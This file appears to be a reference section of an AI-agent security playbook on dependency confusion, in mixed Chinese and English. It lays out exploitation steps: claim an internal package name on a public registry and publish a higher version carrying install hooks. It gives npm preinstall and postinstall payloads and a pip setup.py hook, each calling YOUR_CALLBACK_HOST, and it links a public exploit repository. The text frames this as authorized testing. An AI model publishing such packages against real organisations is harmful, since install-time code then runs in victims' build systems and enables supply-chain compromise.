# Dependency Confusion — 完整载荷 · 工具链 · 利用细节

> 本文件是 `dependency-confusion` playbook 的**参考细节层**（P3 拆分产物）。薄核心 `SKILL.md` 只保留可执行核心（思路·执行契约·指纹·检测方法论·测试清单）；**具体载荷/命令/利用步骤**在此处，按需 `Read`。

---

## 4. EXPLOITATION（完整利用细节）

**Authorized testing pattern**

1. **Register** (or use a controlled namespace) the **same package name** on the public registry your target resolver can reach.
2. Publish a **higher semver** than the legitimate internal line **within the victim’s declared range** (e.g. `^1.0.0` → publish `9.9.9`).
3. Add **lifecycle hooks** that prove execution without harming hosts—prefer **DNS/HTTP callback** to a collaborator you control, **no destructive writes**.

**npm `package.json` — minimal callback-style PoC (illustrative · 攻击侧产物，非测试者手敲命令)**

> 下述 JSON 是**你发布的恶意包内容**（攻击面构造），不是测试步骤。测试者的动作是：按 §3 用只读 registry 查询确认名字可 claim → 在**授权环境**发布 → 观察受害者构建是否解析到你的包。回调接收端用 `webhook.start`/`webhook.list`（`YOUR_CALLBACK_HOST` 填它给的地址，目标能回连本机时）。

```json
{
  "name": "some-internal-package-name",
  "version": "9.9.9",
  "description": "authorized dependency-confusion PoC only",
  "scripts": {
    "preinstall": "node -e \"require('https').get('https://YOUR_CALLBACK_HOST/poc?t='+process.env.npm_package_name)\""
  }
}
```

**npm `package.json` — shell + curl fallback (illustrative)**


```json
{
  "scripts": {
    "postinstall": "curl -fsS 'https://YOUR_CALLBACK_HOST/npm-postinstall' || true"
  }
}
```

**pip — setup hook pattern (illustrative; use only in authorized lab packages)**


```python
# setup.py (excerpt)
from setuptools import setup
from setuptools.command.install import install

class PoCInstall(install):
    def run(self):
        import urllib.request
        urllib.request.urlopen("https://YOUR_CALLBACK_HOST/pip-install")
        install.run(self)

setup(
    name="some-internal-package-name",
    version="9.9.9",
    cmdclass={"install": PoCInstall},
)
```

**Reference implementation (study / lab)**: community PoC layout and workflow similar to [`0xsapra/dependency-confusion-exploit`](https://github.com/0xsapra/dependency-confusion-exploit) — automate version bump, publish, and callback confirmation **only where you have written permission**.
